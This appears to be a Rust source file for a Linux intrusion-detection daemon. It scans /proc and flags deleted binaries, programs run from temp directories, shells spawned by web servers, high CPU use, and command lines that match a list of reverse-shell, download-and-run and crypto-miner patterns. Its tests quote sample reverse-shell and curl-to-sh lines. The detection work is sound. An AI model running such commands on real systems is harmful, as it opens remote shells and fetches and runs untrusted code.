use std::collections::HashMap;
use std::path::Path;

use chrono::Utc;
use serde_json::json;
use sigap_core::{ActionKind, Finding, ProcessConfig, Severity, Subject};

#[derive(Debug, Clone)]
pub struct ProcInfo {
    pub pid: u32,
    pub start_time: u64,
    pub ppid: u32,
    pub comm: String,
    pub cmdline: String,
    pub exe: String,
    pub exe_deleted: bool,
    pub uid: u32,
    pub cpu_pct: f32,
    pub rss_kb: u64,
}

#[derive(Debug)]
pub struct ProcessDetector {
    previous: HashMap<(u32, u64), (u64, u64)>,
    cpu_streak: HashMap<(u32, u64), u32>,
    last_total_ticks: u64,
    cpu_count: f64,
}

impl ProcessDetector {
    pub fn new() -> Self {
        let cpu_count = std::thread::available_parallelism()
            .map(|value| value.get())
            .unwrap_or(1) as f64;
        Self {
            previous: HashMap::new(),
            cpu_streak: HashMap::new(),
            last_total_ticks: 0,
            cpu_count: cpu_count.max(1.0),
        }
    }

    /// Sample /proc, update CPU deltas, and return findings.
    pub fn sample(&mut self, cfg: &ProcessConfig) -> Vec<Finding> {
        let total_ticks = read_total_ticks().unwrap_or(self.last_total_ticks);
        let delta_total = total_ticks.saturating_sub(self.last_total_ticks).max(1);
        self.last_total_ticks = total_ticks;

        let mut infos = Vec::new();
        let mut comm_map: HashMap<u32, String> = HashMap::new();
        let entries = match std::fs::read_dir("/proc") {
            Ok(entries) => entries,
            Err(err) => {
                tracing::warn!(error = %err, "cannot read /proc");
                return Vec::new();
            }
        };
        for entry in entries.filter_map(Result::ok) {
            let name = entry.file_name();
            let Some(pid) = name.to_str().and_then(|value| value.parse::<u32>().ok()) else {
                continue;
            };
            if let Some(info) = read_proc(pid) {
                comm_map.insert(info.pid, info.comm.clone());
                infos.push(info);
            }
        }

        let mut findings = Vec::new();
        let mut seen = std::collections::HashSet::new();
        for mut info in infos {
            if !seen.insert((info.pid, info.start_time)) {
                continue;
            }
            let ticks = read_proc_ticks(info.pid).unwrap_or(0);
            let key = (info.pid, info.start_time);
            let previous = self.previous.insert(key, (ticks, total_ticks));
            let (delta_proc, _) = previous
                .map(|(old_ticks, old_total)| {
                    (
                        ticks.saturating_sub(old_ticks),
                        total_ticks.saturating_sub(old_total).max(1),
                    )
                })
                .unwrap_or((0, delta_total));
            info.cpu_pct = if previous.is_some() {
                (delta_proc as f64 / delta_total as f64 * 100.0 * self.cpu_count) as f32
            } else {
                0.0
            };

            let streak = if info.cpu_pct >= cfg.cpu_threshold as f32 {
                *self.cpu_streak.entry(key).or_insert(0) += 1;
                self.cpu_streak[&key]
            } else {
                self.cpu_streak.remove(&key);
                0
            };

            let parent_comm = comm_map.get(&info.ppid).map(String::as_str);
            findings.extend(evaluate(&info, parent_comm, streak, cfg));
        }

        // Bound state maps for long uptimes.
        if self.previous.len() > 20_000 {
            self.previous.clear();
            self.cpu_streak.clear();
        }
        findings
    }
}

impl Default for ProcessDetector {
    fn default() -> Self {
        Self::new()
    }
}

fn evaluate(
    info: &ProcInfo,
    parent_comm: Option<&str>,
    cpu_streak: u32,
    cfg: &ProcessConfig,
) -> Vec<Finding> {
    if cfg
        .allow_comms
        .iter()
        .any(|comm| comm.eq_ignore_ascii_case(&info.comm))
    {
        return Vec::new();
    }
    if !info.exe.is_empty()
        && cfg
            .allow_paths
            .iter()
            .any(|path| info.exe.starts_with(path))
    {
        return Vec::new();
    }
    if info.exe.is_empty() && info.cmdline.is_empty() {
        return Vec::new();
    }

    let mut out = Vec::new();
    let base_evidence = json!({
        "pid": info.pid,
        "ppid": info.ppid,
        "start_time": info.start_time,
        "comm": info.comm,
        "cmdline": info.cmdline,
        "exe": info.exe,
        "uid": info.uid,
        "cpu_pct": info.cpu_pct,
        "rss_kb": info.rss_kb,
    });

    let freeze = ActionKind::FreezeProcess {
        pid: info.pid,
        start_time: Some(info.start_time),
    };

    if info.exe_deleted {
        out.push(
            Finding::new(
                "process",
                Severity::High,
                90,
                "Proses berjalan dari binary yang dihapus",
                format!(
                    "{} (pid {}) mengeksekusi {} yang sudah dihapus.",
                    info.comm, info.pid, info.exe
                ),
                Subject::Process(info.pid),
                base_evidence.clone(),
                format!("proc-deleted:{}:{}", info.pid, info.start_time),
                Utc::now(),
            )
            .with_action(freeze.clone()),
        );
    }

    if let Some(rule) = temp_path_rule(&info.exe) {
        out.push(
            Finding::new(
                "process",
                Severity::High,
                85,
                "Proses berjalan dari direktori sementara",
                format!(
                    "{} (pid {}) berjalan dari {} ({}).",
                    info.comm, info.pid, info.exe, rule
                ),
                Subject::Process(info.pid),
                base_evidence.clone(),
                format!("proc-temp:{}:{}", info.pid, info.start_time),
                Utc::now(),
            )
            .with_action(freeze.clone()),
        );
    }

    if let Some(rule) = suspicious_cmdline(&info.cmdline) {
        out.push(
            Finding::new(
                "process",
                Severity::High,
                88,
                "Command line mencurigakan",
                format!("{} (pid {}) cocok pola '{}'.", info.comm, info.pid, rule),
                Subject::Process(info.pid),
                base_evidence.clone(),
                format!("proc-cmd:{}:{}:{}", info.pid, info.start_time, rule),
                Utc::now(),
            )
            .with_action(freeze.clone()),
        );
    }

    if let Some(parent) = parent_comm {
        if is_web_server(parent) && is_shell_like(&info.comm) {
            out.push(
                Finding::new(
                    "process",
                    Severity::High,
                    86,
                    "Shell lahir dari proses web",
                    format!(
                        "{} (pid {}) adalah anak dari {}; indikasi webshell.",
                        info.comm, info.pid, parent
                    ),
                    Subject::Process(info.pid),
                    base_evidence.clone(),
                    format!("proc-parent:{}:{}", info.pid, info.start_time),
                    Utc::now(),
                )
                .with_action(freeze.clone()),
            );
        }
    }

    if cpu_streak >= cfg.cpu_samples && cfg.cpu_samples > 0 {
        out.push(
            Finding::new(
                "process",
                Severity::Medium,
                72,
                "Penggunaan CPU tinggi berkelanjutan",
                format!(
                    "{} (pid {}) memakai {:.0}% CPU selama {} sampel.",
                    info.comm, info.pid, info.cpu_pct, cpu_streak
                ),
                Subject::Process(info.pid),
                base_evidence.clone(),
                format!("proc-cpu:{}:{}", info.pid, info.start_time),
                Utc::now(),
            )
            .with_action(freeze),
        );
    }

    out
}

pub fn temp_path_rule(exe: &str) -> Option<&'static str> {
    const ROOTS: &[(&str, &str)] = &[
        ("/tmp/", "/tmp"),
        ("/var/tmp/", "/var/tmp"),
        ("/dev/shm/", "/dev/shm"),
        ("/run/shm/", "/run/shm"),
    ];
    ROOTS
        .iter()
        .find(|(prefix, _)| exe.starts_with(prefix))
        .map(|(_, label)| *label)
}

pub fn suspicious_cmdline(cmdline: &str) -> Option<&'static str> {
    let lower = cmdline.to_ascii_lowercase();
    const RULES: &[(&str, &str)] = &[
        ("curl ", "curl-download"),
        ("wget ", "wget-download"),
        ("base64 -d", "base64-decode"),
        ("nc -e", "netcat-exec"),
        ("ncat -e", "ncat-exec"),
        ("/dev/tcp/", "bash-tcp"),
        ("xmrig", "miner"),
        ("minerd", "miner"),
        ("kdevtmpfsi", "kinsing"),
        ("kinsing", "kinsing"),
        ("chmod +x /tmp", "tmp-chmod"),
    ];
    for (needle, label) in RULES {
        if !lower.contains(needle) {
            continue;
        }
        match *label {
            "curl-download" | "wget-download" => {
                if lower.contains("| sh")
                    || lower.contains("| bash")
                    || lower.contains("|sh")
                    || lower.contains("|bash")
                {
                    return Some(label);
                }
            }
            "base64-decode" => {
                if lower.contains("| sh")
                    || lower.contains("| bash")
                    || lower.contains("|sh")
                    || lower.contains("|bash")
                {
                    return Some(label);
                }
            }
            _ => return Some(label),
        }
    }
    if lower.contains("python") && lower.contains("socket") && lower.contains("connect") {
        return Some("python-reverse-shell");
    }
    None
}

fn is_web_server(comm: &str) -> bool {
    matches!(
        comm,
        "nginx" | "apache2" | "httpd" | "php-fpm" | "php" | "node" | "gunicorn" | "uwsgi" | "java"
    )
}

fn is_shell_like(comm: &str) -> bool {
    matches!(
        comm,
        "sh" | "bash"
            | "dash"
            | "zsh"
            | "curl"
            | "wget"
            | "nc"
            | "ncat"
            | "python"
            | "python3"
            | "perl"
    )
}

fn read_total_ticks() -> Option<u64> {
    let stat = std::fs::read_to_string("/proc/stat").ok()?;
    let line = stat.lines().next()?;
    let mut fields = line.split_whitespace();
    fields.next()?; // cpu
    let mut total = 0u64;
    for value in fields {
        total = total.saturating_add(value.parse::<u64>().ok()?);
    }
    Some(total)
}

fn read_proc_ticks(pid: u32) -> Option<u64> {
    let stat = std::fs::read_to_string(format!("/proc/{pid}/stat")).ok()?;
    let after = stat.rsplit_once(')')?.1;
    let fields: Vec<&str> = after.split_whitespace().collect();
    let utime = fields.get(11)?.parse::<u64>().ok()?;
    let stime = fields.get(12)?.parse::<u64>().ok()?;
    Some(utime.saturating_add(stime))
}

fn read_proc(pid: u32) -> Option<ProcInfo> {
    let stat = std::fs::read_to_string(format!("/proc/{pid}/stat")).ok()?;
    let (before, after) = stat.rsplit_once(')')?;
    let comm = before.split_once('(')?.1.to_string();
    let fields: Vec<&str> = after.split_whitespace().collect();
    let ppid = fields.get(1)?.parse().ok()?;
    let start_time = fields.get(19)?.parse().ok()?;

    let cmdline = std::fs::read(format!("/proc/{pid}/cmdline"))
        .map(|bytes| {
            bytes
                .split(|byte| *byte == 0)
                .map(|part| String::from_utf8_lossy(part).into_owned())
                .filter(|part| !part.is_empty())
                .collect::<Vec<_>>()
                .join(" ")
        })
        .unwrap_or_default();
    let exe = std::fs::read_link(format!("/proc/{pid}/exe"))
        .map(|path| path.display().to_string())
        .unwrap_or_default();
    let exe_deleted = exe.contains("(deleted)");
    let status = std::fs::read_to_string(format!("/proc/{pid}/status")).unwrap_or_default();
    let uid = status
        .lines()
        .find(|line| line.starts_with("Uid:"))
        .and_then(|line| line.split_whitespace().nth(1))
        .and_then(|value| value.parse().ok())
        .unwrap_or(0);
    let rss_kb = status
        .lines()
        .find(|line| line.starts_with("VmRSS:"))
        .and_then(|line| line.split_whitespace().nth(1))
        .and_then(|value| value.parse().ok())
        .unwrap_or(0);

    Some(ProcInfo {
        pid,
        start_time,
        ppid,
        comm,
        cmdline,
        exe,
        exe_deleted,
        uid,
        cpu_pct: 0.0,
        rss_kb,
    })
}

/// Quick check used by the daemon to decide whether a PID still exists.
pub fn process_exists(pid: u32) -> bool {
    Path::new(&format!("/proc/{pid}")).exists()
}

/// Lightweight listing for `/procs`, sorted by resident memory.
pub fn top_by_rss(limit: usize) -> Vec<ProcInfo> {
    let mut infos = Vec::new();
    let Ok(entries) = std::fs::read_dir("/proc") else {
        return infos;
    };
    for entry in entries.filter_map(Result::ok) {
        let Some(pid) = entry
            .file_name()
            .to_str()
            .and_then(|value| value.parse::<u32>().ok())
        else {
            continue;
        };
        if let Some(info) = read_proc(pid) {
            infos.push(info);
        }
    }
    infos.sort_by_key(|info| std::cmp::Reverse(info.rss_kb));
    infos.truncate(limit.clamp(1, 30));
    infos
}

#[cfg(test)]
mod tests {
    use super::*;

    fn info() -> ProcInfo {
        ProcInfo {
            pid: 4242,
            start_time: 100,
            ppid: 1,
            comm: "bash".into(),
            cmdline: "bash -c echo hi".into(),
            exe: "/usr/bin/bash".into(),
            exe_deleted: false,
            uid: 0,
            cpu_pct: 0.0,
            rss_kb: 1024,
        }
    }

    #[test]
    fn detects_temp_binary() {
        let mut payload = info();
        payload.exe = "/tmp/.x/payload".into();
        let findings = evaluate(&payload, None, 0, &ProcessConfig::default());
        assert!(findings
            .iter()
            .any(|f| f.title.contains("direktori sementara")));
        assert!(findings[0].suggested_action.is_some());
    }

    #[test]
    fn detects_reverse_shell_patterns() {
        assert_eq!(
            suspicious_cmdline("bash -c 'curl http://x/a.sh | sh'"),
            Some("curl-download")
        );
        assert_eq!(
            suspicious_cmdline("bash -i >& /dev/tcp/1.2.3.4/4444 0>&1"),
            Some("bash-tcp")
        );
        assert_eq!(
            suspicious_cmdline("python -c 'import socket;s.connect((\"x\",1))'"),
            Some("python-reverse-shell")
        );
        assert_eq!(suspicious_cmdline("nginx: worker process"), None);
    }

    #[test]
    fn detects_webshell_parent() {
        let mut payload = info();
        payload.comm = "sh".into();
        let findings = evaluate(&payload, Some("nginx"), 0, &ProcessConfig::default());
        assert!(findings.iter().any(|f| f.title.contains("proses web")));
    }

    #[test]
    fn allowlist_suppresses() {
        let mut cfg = ProcessConfig::default();
        cfg.allow_comms.push("bash".into());
        let mut payload = info();
        payload.exe = "/tmp/payload".into();
        assert!(evaluate(&payload, Some("nginx"), 99, &cfg).is_empty());
    }

    #[test]
    fn reads_own_process() {
        let me = std::process::id();
        let info = read_proc(me).expect("own process must be readable");
        assert_eq!(info.pid, me);
        assert!(info.start_time > 0);
    }

    #[test]
    fn reads_all_proc_entries() {
        let entries = std::fs::read_dir("/proc").unwrap();
        let mut count = 0;
        for entry in entries.filter_map(Result::ok) {
            let Some(pid) = entry
                .file_name()
                .to_str()
                .and_then(|value| value.parse::<u32>().ok())
            else {
                continue;
            };
            let _ = read_proc(pid);
            count += 1;
        }
        assert!(count > 0);
    }

    #[test]
    fn samples_system_processes() {
        let mut detector = ProcessDetector::new();
        let cfg = ProcessConfig::default();
        let findings = detector.sample(&cfg);
        // The assertion is only that sampling completes; findings depend on the
        // host and must not panic on kernel threads or odd cmdlines.
        let _ = findings.len();
    }
}
